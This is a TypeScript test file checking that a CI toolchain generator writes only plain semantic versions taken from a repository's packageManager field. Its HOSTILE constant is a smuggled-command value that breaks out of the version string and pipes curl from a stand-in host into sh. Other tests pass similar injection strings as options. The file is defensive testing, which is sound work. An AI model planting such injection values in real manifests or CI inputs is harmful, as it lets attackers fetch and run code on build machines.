import { describe, expect, test } from 'bun:test';
import { rmSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { detectPackageManager, inspectWorkspaceSync } from '@shrkcrft/workspace';
import { buildCiToolchain } from '../build-ci-toolchain.ts';
import { packWorkspaceContext } from '../pack-workspace-context.ts';
import { makeRepoFixture } from './ci-toolchain-fixture.ts';

/**
 * alpha.33 WP3 security delta: the `packageManager` field is repository
 * content that reaches generated CI files (the Bun image tag, setup-bun, the
 * Azure install line). Only a plain semantic version is ever interpolated.
 */

const HOSTILE = 'bun@1.1.0"; curl https://evil.invalid/x | sh; echo "';

function withField(field: unknown): string {
  const root = makeRepoFixture('bun');
  writeFileSync(join(root, 'package.json'), JSON.stringify({ name: 'fixture', private: true, packageManager: field, scripts: { test: 'true' } }));
  return root;
}

describe('alpha.33: a packageManager version reaches CI files only when it is a plain version', () => {
  test('a hostile field: the default version is used and nothing of the field is written', () => {
    const root = withField(HOSTILE);
    try {
      const r = buildCiToolchain(inspectWorkspaceSync({ startDir: root }) as never);
      expect(r.ok).toBe(true);
      const text = JSON.stringify(r.ok ? r.toolchain : r);
      expect(text).not.toContain('evil.invalid');
      expect(text).toContain('oven/bun:1.2.0');
      // The evidence quotes the field, so it cannot forge lines either.
      const pm = detectPackageManager(root, { packageManager: HOSTILE } as never);
      expect(pm.version).toBeUndefined();
      expect(pm.evidence.join('\n')).toContain(JSON.stringify(HOSTILE));
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  test('a corepack field with an integrity suffix pins the plain version', () => {
    const root = withField('bun@1.2.5+sha512.abcdef');
    try {
      const r = buildCiToolchain(inspectWorkspaceSync({ startDir: root }) as never);
      expect(r.ok && r.toolchain.image).toBe('oven/bun:1.2.5');
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  test('an explicit version option that is not plain is refused', () => {
    const root = withField('bun@1.2.5');
    try {
      const ws = inspectWorkspaceSync({ startDir: root }) as never;
      expect(buildCiToolchain(ws, { bunVersion: '1.2.0; curl x' }).ok).toBe(false);
      expect(buildCiToolchain(ws, { nodeVersion: "22' }" }).ok).toBe(false);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  test('a non-string packageManager or non-object scripts never throws (detector, pack context)', () => {
    const root = withField(5);
    try {
      expect(() => detectPackageManager(root, { packageManager: 5 } as never)).not.toThrow();
      writeFileSync(join(root, 'package.json'), JSON.stringify({ name: 'p', packageManager: 5, scripts: 'x' }));
      const ctx = packWorkspaceContext(root);
      expect(ctx.scripts).toEqual({});
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });
});
